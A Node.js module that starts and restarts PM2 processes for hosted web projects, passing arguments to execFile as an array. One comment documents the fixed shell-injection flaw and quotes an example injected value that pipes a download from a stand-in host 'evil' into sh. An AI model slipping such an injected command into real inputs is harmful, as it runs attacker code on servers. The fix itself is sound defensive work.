'use strict';

const { execFile } = require('child_process');
const { promisify } = require('util');
const execFileAsync = promisify(execFile);

// argv-array execFile (no shell) so nothing in site_name/port/pm2_instances/
// start_args can ever be reinterpreted as shell syntax — previously these
// were concatenated into a single string run via exec() (a shell), so e.g.
// start_args = "; curl evil|sh #" executed arbitrary commands.
async function runPm2(args, opts, pushLog) {
    if (pushLog) pushLog(`$ pm2 ${args.join(' ')}`);
    return execFileAsync('pm2', args, opts);
}

async function startOrRestartPM2(payload, pushLog) {
    const { site_id, site_name, framework, port, start_cmd, start_args, pm2_instances, project_dir } = payload;

    pushLog(`⚙️  Managing PM2 process: ${site_id} (${site_name})...`);

    // Helper for PM2 default start command
    const getDefaultStartCmd = (fw, p) => {
        if (fw === 'NODEJS') return 'npm start';
        if (fw === 'FASTAPI') return `.venv/bin/uvicorn main:app --host 0.0.0.0 --port ${p}`;
        if (fw === 'NESTJS') return 'node dist/main';
        if (fw === 'NEXTJS') return 'npm run start';
        if (fw === 'REACT_SPA') return `serve -s . -l ${p}`;
        // These two have no PM2 process at all (php-fpm / docker). Reaching
        // here means a misrouted call — fail loudly rather than running
        // `npm start` inside a PHP or Docker project.
        if (fw === 'LARAVEL' || fw === 'DOCKER') {
            throw new Error(`${fw} sites are not managed by PM2`);
        }
        return 'npm start';
    };

    const startCommand = start_cmd || getDefaultStartCmd(framework, port);

    try {
        await runPm2(['delete', String(site_id)], { cwd: project_dir }, pushLog);
    } catch (e) {
        // ignore if process doesn't exist under old name
    }

    // New naming convention: domain-port (fallback to site_id if site_name is missing)
    const pmName = site_name ? `${site_name}-${port}` : site_id;

    try {
        await runPm2(['delete', String(pmName)], { cwd: project_dir }, pushLog);
    } catch (e) {
        // ignore if process doesn't exist under new name
    }

    const instances =
        pm2_instances === 'max' ? 'max' : String(parseInt(pm2_instances, 10) || 1);
    const extraArgs =
        typeof start_args === 'string' && start_args.trim()
            ? start_args.trim().split(/\s+/)
            : [];

    const args = [
        'start', startCommand,
        '--name', String(pmName),
        '-i', instances,
        ...(extraArgs.length ? ['--', ...extraArgs] : []),
    ];

    await runPm2(
        args,
        { cwd: project_dir, env: { ...process.env, PORT: String(port) } },
        pushLog,
    );

    await runPm2(['save'], {}, pushLog);
}

module.exports = { startOrRestartPM2 };
